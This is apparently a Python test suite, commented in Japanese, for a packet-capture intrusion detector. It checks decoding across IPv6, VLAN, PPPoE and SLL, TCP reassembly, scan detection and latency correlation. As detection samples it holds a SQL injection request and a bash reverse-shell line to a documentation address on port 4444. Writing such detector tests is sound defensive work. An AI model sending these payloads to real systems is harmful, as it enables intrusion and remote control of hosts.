#!/usr/bin/env python3
"""
パケットの読み取りと判定条件のテスト（packet_core.py と、それを使う pcap_analyzer.py）。

  1. 同じ攻撃が、IPv6・VLAN・PPPoE・tcpdump -i any などどの形で届いても検知できるか
  2. 攻撃の文字列が分割・順序の入れ替わり・再送・番号の一周をまたいでも検知できるか
  3. 攻撃を解説するだけのページや、普通の接続をスキャンと誤らないか
  4. 読めなかったパケットを「検知なし」と区別できるか
通常版と軽量版（analyze_pcap_lite）の両方で確かめる。

実行:  python3 test_packet_core.py
"""
import io
import random
import socket
import sys
import time
import warnings

import dpkt

import pcap_analyzer as pa
from packet_core import StreamScanner

warnings.filterwarnings("ignore")
FAILS, OK = [], 0
S, A, P, F, R = (dpkt.tcp.TH_SYN, dpkt.tcp.TH_ACK, dpkt.tcp.TH_PUSH, dpkt.tcp.TH_FIN, dpkt.tcp.TH_RST)
T0 = 1_750_000_000.0
C, V = "10.0.0.5", "10.0.0.80"
C6, V6 = "2001:db8::5", "2001:db8::80"
SQLI = b"GET /i?id=1%20UNION%20SELECT%20a,b%20FROM%20users HTTP/1.1\r\nHost: x\r\n\r\n"


def check(name, cond, detail=""):
    global OK
    if cond:
        OK += 1
        print(f"  [OK] {name}")
    else:
        FAILS.append(name)
        print(f"  [NG] {name} {detail}")


# ───────────────────────── パケットを作る道具 ─────────────────────────
def l3(src, dst, sp, dp, flags, data=b"", seq=1000, ext=b""):
    t = dpkt.tcp.TCP(sport=sp, dport=dp, flags=flags, seq=seq & 0xFFFFFFFF, data=data)
    if ":" in src:
        body = ext + bytes(t)
        return (b"\x60\0\0\0" + len(body).to_bytes(2, "big") + bytes([60 if ext else 6, 64])
                + socket.inet_pton(socket.AF_INET6, src) + socket.inet_pton(socket.AF_INET6, dst) + body)
    return bytes(dpkt.ip.IP(src=socket.inet_aton(src), dst=socket.inet_aton(dst), p=6, data=t,
                            len=40 + len(data)))


def etype(pkt):
    return b"\x86\xdd" if pkt[0] >> 4 == 6 else b"\x08\x00"


WRAP = {
    "Ethernet": (1, lambda p: b"\2" * 6 + b"\4" * 6 + etype(p) + p),
    "VLAN": (1, lambda p: b"\2" * 12 + b"\x81\x00\x00\x0a" + etype(p) + p),
    "二重VLAN": (1, lambda p: b"\2" * 12 + b"\x88\xa8\x00\x0a\x81\x00\x00\x14" + etype(p) + p),
    "PPPoE": (1, lambda p: b"\2" * 12 + b"\x88\x64\x11\0\0\1" + (len(p) + 2).to_bytes(2, "big")
              + (b"\x00\x57" if p[0] >> 4 == 6 else b"\x00\x21") + p),
    "tcpdump -i any (SLL)": (113, lambda p: b"\0\0\0\1\0\6" + b"\0" * 8 + etype(p) + p),
    "tcpdump -i any (SLL2)": (276, lambda p: etype(p) + b"\0" * 18 + p),
    "raw IP": (101, lambda p: p),
    "loopback": (0, lambda p: b"\2\0\0\0" + p),
}


def capture(packets, link=1, wrap=WRAP["Ethernet"][1]):
    buf = io.BytesIO()
    w = dpkt.pcap.Writer(buf, linktype=link)
    for ts, p in packets:
        w.writepkt(wrap(p) if wrap else p, ts=ts)
    return buf.getvalue()


def request(data, c=C, v=V, dport=80, syn=True, **kw):
    out = [(T0, l3(c, v, 40000, dport, S, seq=1000))] if syn else []
    return out + [(T0 + 1, l3(c, v, 40000, dport, P | A, data, 1001, **kw))]


def segments(parts, isn=1000, order=None):
    pk, seq = [], isn + 1
    for d in parts:
        pk.append(l3(C, V, 40000, 80, P | A, d, seq))
        seq += len(d)
    pk = [pk[i] for i in (order or range(len(pk)))]
    return [(T0, l3(C, V, 40000, 80, S, seq=isn))] + [(T0 + 1 + i * .01, p) for i, p in enumerate(pk)]


def both(data):
    """通常版・軽量版それぞれの結果"""
    return ("通常版", pa.analyze_pcap(data)), ("軽量版", pa.analyze_pcap_lite(data))


def sigs(res):
    return {(a["sig_id"], a["src"]) for a in res["ips_alerts"]}


def expect_sqli(name, data, src=C, hit=True):
    got = {m: ("WEB-SQLI-1", src) in sigs(r) and not r["error"] for m, r in both(data)}
    check(name, all(v == hit for v in got.values()), str(got))


# ───────────────────────── テスト ─────────────────────────
def test_decode():
    for name, (link, wrap) in WRAP.items():
        expect_sqli(f"IPv4 の攻撃を検知: {name}", capture(request(SQLI), link, wrap))
        if name != "loopback":
            expect_sqli(f"IPv6 の攻撃を検知: {name}", capture(request(SQLI, C6, V6), link, wrap), C6)
    ext = b"\x06\x00\x01\x04\0\0\0\0"
    expect_sqli("IPv6 拡張ヘッダ付きの攻撃を検知", capture(request(SQLI, C6, V6, ext=ext)), C6)

    data = capture(request(SQLI, C6, V6))
    check("IPv6 の会話フローが出る", len(pa.get_conversations(data)) == 1)
    for cli, srv in ((C, V), (V, C), ("203.0.113.9", V)):
        for syn in (True, False):       # SYN が写っていなければポート番号で決める
            pk = ([l3(cli, srv, 40000, 80, S)] if syn else []) + [
                l3(cli, srv, 40000, 80, A | P, b"GET", 1001), l3(srv, cli, 80, 40000, A | P, b"200", 5001)]
            s = pa.get_tcp_streams(capture([(T0 + i, p) for i, p in enumerate(pk)]))[0]
            check(f"ストリームの向き {cli}→{srv} SYN{'あり' if syn else 'なし'}",
                  (s["src"], s["dst_port"], s["client_to_server"], s["client_known"]) == (cli, 80, b"GET", syn), str(s))
    check("IPv6 のストリームを再構成できる", pa.get_tcp_streams(data)[0]["client_to_server"] == SQLI)
    check("IPv6 で絞り込める", len(pa.filter_pcap(data, ip=C6)) == 2)

    private = {"fd00::1": True, "fe80::1": True, "::1": True, "ff02::1": True, "::ffff:10.0.0.1": True,
               "2001:db8::1": False, "::ffff:8.8.8.8": False, "10.0.0.1": True, "8.8.8.8": False}
    bad = {ip: pa._is_private_ip(ip) for ip, want in private.items() if pa._is_private_ip(ip) != want}
    check("内部・外部アドレスの区別（IPv6 を含む）", not bad, str(bad))


def test_unparsed():
    good = request(b"GET / HTTP/1.1\r\n\r\n")
    for mode, res in both(capture(good)):
        st = res["parse_stats"]
        check(f"{mode}: 全部読めたら警告なし", st["warning"] == "" and st["ipv4"] == 2, str(st))
    eth = WRAP["Ethernet"][1]
    pk = [(t, eth(p)) for t, p in good] + [(T0 + 2, b"\2" * 12 + b"\x08\x00" + b"\x45\0\0"),
                                          (T0 + 3, eth(good[0][1])[:14 + 24])]
    for mode, res in both(capture(pk, wrap=None)):
        st = res["parse_stats"]
        check(f"{mode}: 途中で切れたパケットを数えて警告", st["unparsed"] == 2 and st["warning"], str(st))
    for mode, res in both(capture([(T0, b"\x80" * 60)] * 3, link=105, wrap=None)):
        st = res["parse_stats"]
        check(f"{mode}: 未対応のリンク種別を警告", st["unparsed"] == 3 and "802.11" in st["warning"], str(st))
    lldp = capture([(T0, b"\2" * 12 + b"\x88\xcc" + b"\0" * 46)], wrap=None)
    check("LLDP など IP 以外は読み取り失敗にしない", pa.analyze_pcap(lldp)["parse_stats"]["unparsed"] == 0)


def test_streams():
    k = SQLI.index(b"UNION") + 3
    a, b, c = SQLI[:k], SQLI[k:k + 6], SQLI[k + 6:]
    expect_sqli("2 つに分割された攻撃を検知", capture(segments([a, b + c])))
    expect_sqli("順序が入れ替わった攻撃を検知", capture(segments([a, b, c], order=[2, 0, 1])))
    expect_sqli("再送が混ざった攻撃を検知", capture(segments([a, b, c], order=[0, 0, 1, 1, 2])))
    expect_sqli("1 バイトずつの攻撃を検知", capture(segments([SQLI[i:i + 1] for i in range(len(SQLI))])))
    expect_sqli("シーケンス番号が一周する攻撃を検知", capture(segments([a, b, c], isn=0xFFFFFFFF - k - 2)))
    post = b"POST /f HTTP/1.1\r\nHost: x\r\n\r\na=" + b"x" * 2050 + b"&id=1 UNION SELECT a,b FROM users"
    expect_sqli("2000 バイトより後ろの攻撃を検知", capture(request(post)))
    big = b"POST /f HTTP/1.1\r\nHost: x\r\n\r\na=" + b"x" * 30000 + b"&id=1 UNION SELECT a,b FROM u" + b"y" * 9000
    expect_sqli("長い通信の途中の攻撃を検知", capture(segments([big[i:i + 1400] for i in range(0, len(big), 1400)])))
    jp = "あ".encode() * 700
    expect_sqli("日本語が 2000 バイトの境目で切れても検知", capture(request(b"POST /?q=1 UNION SELECT 1 HTTP/1.1\r\n\r\n" + jp)))

    gap = segments([a, b, c])
    del gap[2]      # 真ん中のパケットが欠けている
    expect_sqli("欠けた区間の前後はつながない", capture(
        segments([b"GET /?q=1 UNION ", b"_" * 5, b"SELECT a HTTP/1.1\r\n\r\n"], order=[0, 2])), hit=False)

    res = pa.analyze_pcap(capture(request(SQLI)))
    check("1 パケットの攻撃を二重に数えない", [a_["count"] for a_ in res["ips_alerts"]] == [1])

    # つないだ結果が元のデータと一致するか（順序・再送・重なりをランダムに）
    rnd, bad = random.Random(1), 0
    for _ in range(1000):
        blob = bytes(rnd.randrange(256) for _ in range(rnd.randrange(50, 12000)))
        blob = b"A" + blob[1:]
        isn, pos, segs = rnd.randrange(1 << 32), 0, []
        while pos < len(blob):
            n = rnd.randrange(1, 1500)
            back = rnd.randrange(0, min(pos, 40) + 1)
            segs.append((pos - back, blob[pos - back:pos + n]))
            pos += n
        whole = len(segs) == 1      # 1 パケットに収まる分はパケット単位の照合に任せる
        for i in range(len(segs) - 1):
            if rnd.random() < .3:
                segs[i], segs[i + 1] = segs[i + 1], segs[i]
        segs += rnd.sample(segs, min(3, len(segs)))
        got = []
        sc = StreamScanner(lambda key, w, ts, start: got.append(w))
        sc.syn("k", isn)
        for off, d in segs:
            sc.feed("k", (isn + 1 + off) & 0xFFFFFFFF, d, 0.0)
        sc.finish()
        # どの 1024 バイトの区間も、どれか 1 つの窓にそのまま入っているはず
        probes = [rnd.randrange(0, max(1, len(blob) - 1000)) for _ in range(20)]
        if not whole and not all(any(blob[q:q + 1000] in w for w in got) for q in probes):
            bad += 1
        bad += sc.pending_bytes != 0 or sc.gaps != 0
    check("ランダムな分割・再送・重なりでも全区間が渡される", bad == 0, f"{bad} 件")

    sc = StreamScanner(lambda *a_: None, max_flows=10, max_pending=100_000)
    for i in range(500):
        for j in range(1, 60):
            sc.feed(i, j * 3000, b"z" * 1400, 0.0)
    held = sum(len(s.buf) + s.pending_bytes for s in sc.flows.values())
    check("メモリの上限を守る", len(sc.flows) <= 10 and held < 300_000, f"{len(sc.flows)} {held}")


def test_direction():
    page = b"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n\r\n<script>1</script><p>use UNION SELECT</p>"
    syn = [(T0, l3(C, V, 40000, 80, S))]
    reply = [(T0 + 1, l3(V, C, 80, 40000, P | A, page, 5001))]
    for name, pk in (("SYN から見えている", syn + reply), ("途中から始まる", reply)):
        for mode, res in both(capture(pk)):
            check(f"{mode}: 攻撃を解説するページを誤検知しない（{name}）", not res["ips_alerts"], str(sigs(res)))
    high = [(T0, l3(V, C, 8080, 40000, P | A, page, 5001)),
            (T0 + 1, l3(V, C, 8080, 40000, P | A, b"<b>UNION SELECT</b>", 5001 + len(page)))]
    check("8080 番の応答の続きも誤検知しない", not pa.analyze_pcap(capture(high))["ips_alerts"])
    expect_sqli("途中から始まる 8080 番への攻撃は検知", capture(request(SQLI, dport=8080, syn=False)))
    # 送信元ポートを 80 にして応答に見せかける
    fake = [(T0, l3(C, V, 80, 8080, S)), (T0 + 1, l3(C, V, 80, 8080, P | A, SQLI, 1001))]
    expect_sqli("送信元ポート 80 からの攻撃も検知", capture(fake))
    shell = b"HTTP/1.1 200 OK\r\n\r\nbash -i >& /dev/tcp/203.0.113.9/4444 0>&1"
    res = pa.analyze_pcap(capture(syn + [(T0 + 1, l3(V, C, 80, 40000, P | A, shell, 5001))]))
    check("応答に入ったマルウェアの兆候は従来どおり検知", ("MAL-REVSHELL-1", V) in sigs(res))


def scan(ports, step, answer=None, data=False, dst=V):
    pk = []
    for i, p in enumerate(ports):
        t, sp = T0 + i * step, 41000 + i
        d = dst(i) if callable(dst) else dst
        pk.append((t, l3(C, d, sp, p, S)))
        if answer:
            pk.append((t + .01, l3(d, C, p, sp, answer)))
        if data:
            pk.append((t + .02, l3(C, d, sp, p, P | A, b"hello", 1001)))
    return capture(pk)


def test_scans():
    many = range(1, 101)
    cases = [
        ("SYN スキャン（応答なし）", scan(many, .01), "high"),
        ("SYN スキャン（拒否）", scan(many, .01, R | A), "high"),
        ("接続スキャン（開いているがデータなし）", scan(range(1, 21), .1, S | A), "medium"),
        ("間隔をあけた遅いスキャン（5 分に 1 回）", scan(range(1, 13), 300, R | A), "medium"),
        ("普通の接続 8 種類・22 時間", scan([22, 53, 80, 443, 445, 3306, 5432, 8080], 10000, S | A, True,
                                          lambda i: f"10.0.1.{i + 1}"), None),
        ("短時間に多数のポートを実際に使う", scan(range(9000, 9020), .1, S | A, True), None),
        ("データなしの接続確認が 1 日に 8 種類", scan(range(9000, 9008), 10000, S | A), None),
    ]
    for name, data, want in cases:
        for mode, res in both(data):
            got = next((s["severity"] for s in res["scan_patterns"] if s["type"] == "port_scan"), None)
            check(f"{mode}: {name} → {want or '検知しない'}", got == want, f"実際: {got}")
    # スキャンに紛れた普通の通信があっても検知する
    mixed = [(T0 + i * .01, l3(C, V, 42000 + i, p, S)) for i, p in enumerate(range(1, 41))]
    mixed += [(T0 + 1, l3(C, V, 50000, 443, S)), (T0 + 1.1, l3(C, V, 50000, 443, P | A, b"x", 1001))]
    check("普通の通信に紛れたスキャンを検知", any(
        s["type"] == "port_scan" for s in pa.analyze_pcap(capture(mixed))["scan_patterns"]))


def http_hop(txns, header="X-Request-Id: r1", c=C, v=V):
    """1 地点の pcap。txns = [(要求の時刻, 応答までの ms), ...]"""
    pk = []
    for n, (t, ms) in enumerate(txns):
        sp, req = 50000 + n, f"GET /api HTTP/1.1\r\nHost: x\r\n{header}\r\n\r\n".encode()
        pk += [(T0 + t - 0.002, l3(c, v, sp, 80, S)),
               (T0 + t, l3(c, v, sp, 80, P | A, req, 1001)),
               (T0 + t + ms / 1000, l3(v, c, 80, sp, P | A, b"HTTP/1.1 200 OK\r\n\r\nok", 5001))]
    return capture(sorted(pk, key=lambda x: x[0]))


def e2e(**hops):
    r = pa.correlate_e2e_transactions(hops)["correlated"]
    return r[0] if len(r) == 1 else {"slowest_hop": f"{len(r)} 件に分かれた", "breakdown": [], "e2e_span_ms": None}


def own(r):
    return {b["hop"]: b["own_ms"] for b in r["breakdown"]}


def test_e2e():
    print("複数地点の突き合わせ")
    client, lb, app = http_hop([(0, 480)]), http_hop([(.015, 450)]), http_hop([(.02, 440)])
    r = e2e(client=client, lb=lb, app=app)
    check("アプリが遅いときは app を指す", r["slowest_hop"] == "app", str(r))
    check("隣どうしの差で内訳を出す", own(r) == {"client": 30, "lb": 10, "app": 440}, str(own(r)))
    check("内訳の合計は全体の時間と同じ", sum(own(r).values()) == r["e2e_span_ms"] == 480, str(r))
    r = e2e(client=client, lb=lb, app=http_hop([(.4, 50)]))
    check("LB とアプリの間が遅いときは lb を指す", r["slowest_hop"] == "lb" and own(r)["lb"] == 400, str(r))
    r = e2e(client=client, lb=http_hop([(.2, 60)]), app=http_hop([(.21, 50)]))
    check("クライアントと LB の間が遅いときは client を指す", r["slowest_hop"] == "client", str(r))
    for off in (-3, 3):
        r = e2e(client=client, lb=lb, app=http_hop([(off, 440)]))
        check(f"時計が {off} 秒ずれても結果が変わらない", (r["slowest_hop"], r["e2e_span_ms"]) == ("app", 480), str(r))
    r = e2e(app=app, client=client, lb=lb)
    check("渡す順番によらない", [b["hop"] for b in r["breakdown"]] == ["client", "lb", "app"], str(r))
    r = e2e(client=client, app=http_hop([(.05, 100), (.2, 100)]))
    check("内側の呼び出しが 2 回続くときは足す", own(r) == {"client": 280, "app": 200}, str(own(r)))
    r = e2e(client=client, app=http_hop([(.05, 100), (.05, 100)]))
    check("並列の呼び出しは二重に数えない", own(r) == {"client": 380, "app": 100}, str(own(r)))
    check("1 地点だけなら遅い場所を決めない", e2e(client=client)["slowest_hop"] is None)
    tp = "traceparent: 00-4bf92f3577b34da6a3ce929d0e0e4736-%s-01"
    r = e2e(client=http_hop([(0, 480)], tp % "00f067aa0ba902b7"), app=http_hop([(.02, 440)], tp % "b7ad6b7169203331"))
    check("traceparent は中継で parent-id が変わってもつながる", r["slowest_hop"] == "app", str(r))


def test_speed():
    # 先読みだけのパターンは、書き方を誤ると長さの 2 乗で遅くなる。候補に残る語を混ぜて測る
    text = (b"decrypt negotiat intel chrome/87.0.4280.88 form-data " + b"word " * 1000)[:4096]
    slow = []
    for sig in pa._IPS_SIGNATURES:
        t = min(_elapsed(sig["re"], text) for _ in range(3))
        if t > 0.02:
            slow.append(f"{sig['id']} {t * 1000:.0f}ms")
    check("4KB の照合に 20 ミリ秒を超えるシグネチャがない", not slow, str(slow))


def _elapsed(rx, text):
    start = time.perf_counter()
    rx.search(text)
    return time.perf_counter() - start


def main() -> int:
    for t in (test_decode, test_unparsed, test_streams, test_direction, test_scans, test_e2e, test_speed):
        t()
    print(f"{OK}/{OK + len(FAILS)} 件 OK")
    for f in FAILS:
        print("[FAIL]", f)
    return 1 if FAILS else 0


if __name__ == "__main__":
    sys.exit(main())
